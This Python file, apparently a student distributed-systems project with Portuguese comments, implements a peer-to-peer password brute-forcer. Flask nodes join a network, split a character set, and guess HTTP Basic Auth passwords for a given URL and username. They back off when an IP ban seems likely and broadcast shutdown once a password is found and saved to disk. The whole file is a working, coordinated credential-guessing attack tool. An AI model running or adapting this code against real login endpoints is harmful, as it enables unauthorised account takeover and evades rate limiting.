import threading
import time
import sys
import requests
from flask import Flask, request, jsonify
from queue import Queue
import itertools
from requests.auth import HTTPBasicAuth
import os
import socket

#Configurações 
PORT = int(os.getenv("PORT", 8001)) 
LOCAL_IP = socket.gethostbyname(socket.gethostname())
SELF_ADDRESS = f"{LOCAL_IP}:{PORT}"
SHUTDOWN_FLAG = threading.Event()


PEERS = set()
STATS = {
    SELF_ADDRESS: {
        "attempts": 0,
        "successes": 0
    }
}

TARGETS :list = []
COMMAND_QUEUE = Queue()
BF_QUEUE = Queue()

FAIL_COUNTS = {}
MAX_FAILS = 3  # Número de falhas consecutivas antes de remover o peer

#Thread 1: Flask 

app = Flask(__name__)

@app.route("/")
def index():
    return "Servidor ativo", 200

@app.route("/shutdown", methods=["POST"])
def shutdown():
    SHUTDOWN_FLAG.set()
    while not BF_QUEUE.empty():
        BF_QUEUE.get()
    print(f"[SHUTDOWN]  Sinal de parada recebido em {SELF_ADDRESS}")
    return jsonify({"status": "shutdown received"}), 200


@app.route("/stats", methods=["GET"])
def stats():
    response = {
        "all":{
            "attempts": sum(stat["attempts"] for stat in STATS.values()),
            "successes": sum(stat["successes"] for stat in STATS.values())
        },
        "nodes":[
            {
                "address": address,
                "attempts": stat["attempts"]
            } for address, stat in STATS.items()
        ],
        "targets": [
            target for target in TARGETS
        ]
    }
    return jsonify(response), 200



@app.route("/join", methods=["POST"])
def join():
    data = request.get_json()
    new_peer = data.get("address")
    if not new_peer:
        return jsonify({"error": "missing address"}), 400

    # Força o uso de IP:porta se vier nome de container
    host, sep, port = new_peer.partition(':')
    try:
        # Se não for IP, tenta resolver para IP
        socket.inet_aton(host)
        ip = host
    except OSError:
        # Não é IP, tenta resolver nome
        try:
            ip = socket.gethostbyname(host)
        except Exception:
            ip = host  # fallback, mantém como está se não resolver
    new_peer = f"{ip}:{port}"

    # Garante que o peer aparece em STATS
    if new_peer not in STATS:
        STATS[new_peer] = {"attempts": 0, "successes": 0}

    reply_expected = request.headers.get("X-From-Node") != "1"
    if reply_expected:
        reply_queue = Queue()
        node_cmd = {
            "type": "join",
            "address": new_peer,
            "reply_queue": reply_queue
        }
        COMMAND_QUEUE.put(node_cmd)
        try:
            response = reply_queue.get(timeout=5)
            return jsonify({"peers": response}), 200
        except Exception as e:
            print(f"[JOIN] Erro ao obter resposta: {e}")
            return jsonify({"error": f"{e}"}), 500
    else:
        node_cmd = {
            "type": "join",
            "address": new_peer,
            "reply_queue": None
        }
        COMMAND_QUEUE.put(node_cmd)
        return jsonify({"status": "propagated"}), 200

@app.route("/target", methods=["POST"])
def target():
    data = request.get_json()
    if not data or "url" not in data or "username" not in data:
        return jsonify({"error": "missing url or username"}), 400
    node_cmd = {
        "type": "start_attack",
        "url": data["url"],
        "username": data["username"],
        "propagated": True
    }
    TARGETS.append({
        "url": data["url"],
        "username": data["username"],
        "time": 0,
        "attempts": 0
    })
    COMMAND_QUEUE.put(node_cmd)
    return jsonify({"status": "ataque distribuído"}), 200

@app.route("/network", methods=["GET"])
def network():
    return jsonify({"self": SELF_ADDRESS, "peers": list(PEERS)}), 200


@app.route("/start", methods=["POST"])
def start_attack():
    data = request.get_json()
    url = data.get("url")
    username = data.get("username")
    if not url or not username:
        return jsonify({"error": "Missing url or username"}), 400
    node_cmd = {
        "type": "start_attack",
        "url": url,
        "username": username
    }
    COMMAND_QUEUE.put(node_cmd)
    return jsonify({"status": "attack started"}), 200


@app.route("/keep", methods=["GET", "POST"])
def keep_alive():
    data = request.get_json()
    owner_address = data.get("address")
    if not owner_address:
        return jsonify({"error": "missing address"}), 400

    # Corrigido para evitar KeyError
    default_status = {"attempts": 0, "successes": 0}
    return jsonify({"status": STATS.get(SELF_ADDRESS, default_status)}), 200



def flask_thread():
    app.run(host="0.0.0.0", port=PORT, debug=False, use_reloader=False)

#Thread 2: Node Manager

def node_thread():
    print(f"[NODE] Thread iniciada em {SELF_ADDRESS}")
    while True:
        try:
            if not COMMAND_QUEUE.empty():
                cmd = COMMAND_QUEUE.get()
                print(f"[NODE] Comando recebido: {cmd}")

                if cmd["type"] == "join":
                    new_peer = cmd["address"]
                    if new_peer != SELF_ADDRESS and new_peer not in PEERS:
                        PEERS.add(new_peer)
                        print(f"[NODE] Novo peer adicionado: {new_peer}")
                        for known_peer in PEERS.union({SELF_ADDRESS}):
                            if known_peer != new_peer:
                                for attempt in range(3):
                                    try:
                                        requests.post(
                                            f"http://{new_peer}/join",
                                            json={"address": known_peer},
                                            headers={"X-From-Node": "1"},
                                            timeout=2
                                        )
                                        print(f"[NODE] Peer {known_peer} propagado para {new_peer}")
                                        break
                                    except Exception as e:
                                        print(f"[NODE] Tentativa {attempt+1} falhou: {known_peer} → {new_peer}: {e}")
                                        time.sleep(1)
                    if cmd["reply_queue"]:
                        cmd["reply_queue"].put(list(PEERS.union({SELF_ADDRESS})))

                elif cmd["type"] == "start_attack":
                    full_charset = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()-_=+[]{}|;:'\",.<>?/\\"
                    all_nodes = sorted(list(PEERS.union({SELF_ADDRESS})))
                    total_nodes = len(all_nodes)
                    my_index = all_nodes.index(SELF_ADDRESS)

                    def divide_charset(charset, parts):
                        avg = len(charset) // parts
                        remainder = len(charset) % parts
                        chunks = []
                        start = 0
                        for i in range(parts):
                            end = start + avg + (1 if i < remainder else 0)
                            chunks.append(charset[start:end])
                            start = end
                        return chunks

                    charset_chunks = divide_charset(full_charset, total_nodes)
                    my_charset = charset_chunks[my_index]

                    target_data = {
                        "url": cmd["url"],
                        "username": cmd["username"],
                        "charset": my_charset
                    }

                    print(f"[NODE] Iniciando ataque com charset: {my_charset}")
                    BF_QUEUE.put(target_data)

                    if cmd.get("propagated"):
                        for peer in PEERS:
                            if peer != SELF_ADDRESS:
                                try:
                                    requests.post(
                                        f"http://{peer}/start",
                                        json={
                                            "url": cmd["url"],
                                            "username": cmd["username"]
                                        },
                                        timeout=2
                                    )
                                    print(f"[NODE] Propagado ataque para {peer}")
                                except Exception as e:
                                    print(f"[NODE] Falha ao propagar para {peer}: {e}")



            time.sleep(2)
        except Exception as e:
            print(f"[NODE] Erro: {e}")

#Thread 3: Brute Force Manager

def brute_force_thread():
    print(f"[BRUTE-FORCE] Thread ativa em {SELF_ADDRESS}")
    while True:
        if SHUTDOWN_FLAG.is_set():
            time.sleep(1)
            continue

        if not BF_QUEUE.empty():
            job = BF_QUEUE.get()
            url = job['url']
            username = job['username']
            charset = job['charset']
            max_len = 4  #pode se ajustar com PASSWORD_SIZE

            print(f"[BRUTE-FORCE] Ataque iniciado para {url} / {username} com charset {charset}")

            ban_counter = 0
            MAX_BAN_RETRIES = 5

            for length in range(1, max_len + 1):
                if SHUTDOWN_FLAG.is_set():
                    print("[BRUTE-FORCE]  Parando loop externo (length)")
                    return

                for combo in itertools.product(charset, repeat=length):
                    if SHUTDOWN_FLAG.is_set():
                        print("[BRUTE-FORCE] Parando loop interno (combos)")
                        return

                    password = ''.join(combo)
                    print(f"[BRUTE-FORCE] Tentando senha: {password}")

                    try:
                        response = requests.get(url, auth=HTTPBasicAuth(username, password), timeout=2)

                        if response.status_code == 200:
                            print(f"[BRUTE-FORCE] SENHA ENCONTRADA: {password}")
                            STATS[SELF_ADDRESS]["successes"] += 1
                            SHUTDOWN_FLAG.set()

                            # Escreve em ficheiro 
                            with open("found_password.txt", "w") as f:
                                f.write(password)

                            for peer in PEERS:
                                if peer != SELF_ADDRESS:
                                    try:
                                        requests.post(f"http://{peer}/shutdown", timeout=2)
                                        print(f"[BRUTE-FORCE] Shutdown enviado para {peer}")
                                    except Exception as e:
                                        print(f"[BRUTE-FORCE] Erro ao enviar shutdown para {peer}: {e}")
                            return

                        elif response.status_code == 401:
                            ban_counter += 1
                            print(f"[BRUTE-FORCE] 401 com senha: {password} (ban_counter={ban_counter})")

                            if ban_counter >= MAX_BAN_RETRIES:
                                print(f"[BRUTE-FORCE] IP possivelmente banido. Pausando por 5s...")
                                time.sleep(5)
                                ban_counter = 0

                            STATS[SELF_ADDRESS]["attempts"] += 1

                        else:
                            STATS[SELF_ADDRESS]["attempts"] += 1
                            print(f"[BRUTE-FORCE] Status inesperado: {response.status_code} para {password}")

                    except Exception as e:
                        print(f"[BRUTE-FORCE] Erro ao tentar senha {password}: {e}")
                        time.sleep(1)

            print("[BRUTE-FORCE] Nenhuma senha encontrada")
        time.sleep(1)


def keep_alive(self):
    """Enviar uma mensagem periodica aos nodes para verificar se ainda estão conectados"""

    while True: 
        peers_snapshot = list(PEERS)
        for known_peer in peers_snapshot:
            failed = False
            for attempt in range(3):
                try:
                    response = requests.get(
                        f"http://{known_peer}/keep",
                        json={"address": SELF_ADDRESS},
                        headers={"X-From-Node": "1"},
                        timeout=2
                    )
                    if response.status_code == 200:
                        data = response.json()
                        peer_status = STATS[known_peer]
                        if peer_status:
                            peer_status["attempts"] += data["status"].get("attempts", 0)
                            peer_status["successes"] += data["status"].get("successes", 0)
                        # Reset contador de falhas se sucesso
                        FAIL_COUNTS[known_peer] = 0
                        print(f"[NODE] Status atualizado para {known_peer}: {STATS[known_peer]}")
                    else:
                        print(f"[NODE] Erro ao manter conexão com {known_peer}: {response.status_code}")
                        failed = True
                    break
                except Exception as e:
                    print(f"[NODE] Tentativa {attempt+1} falhou: {known_peer} → {known_peer}: {e}")
                    failed = True
                    time.sleep(1)
            if failed:
                FAIL_COUNTS[known_peer] = FAIL_COUNTS.get(known_peer, 0) + 1
                if FAIL_COUNTS[known_peer] >= MAX_FAILS:
                    print(f"[NODE] Peer {known_peer} removido após {MAX_FAILS} falhas consecutivas.")
                    PEERS.discard(known_peer)
                    STATS.pop(known_peer, None)
                    FAIL_COUNTS.pop(known_peer, None)
        time.sleep(3)
        # # check if peer is still alive
        
        






#Main 
if __name__ == "__main__":
    print(f"[MAIN] Iniciando nó em {SELF_ADDRESS}")
    t_flask = threading.Thread(target=flask_thread)
    t_node = threading.Thread(target=node_thread)
    t_brute = threading.Thread(target=brute_force_thread)
    t_keep_alive = threading.Thread(target=keep_alive, args=(SELF_ADDRESS,))

    t_flask.start()
    t_node.start()
    t_brute.start()
    t_keep_alive.start()

    t_flask.join()
    t_node.join()
    t_brute.join()
    t_keep_alive.join()





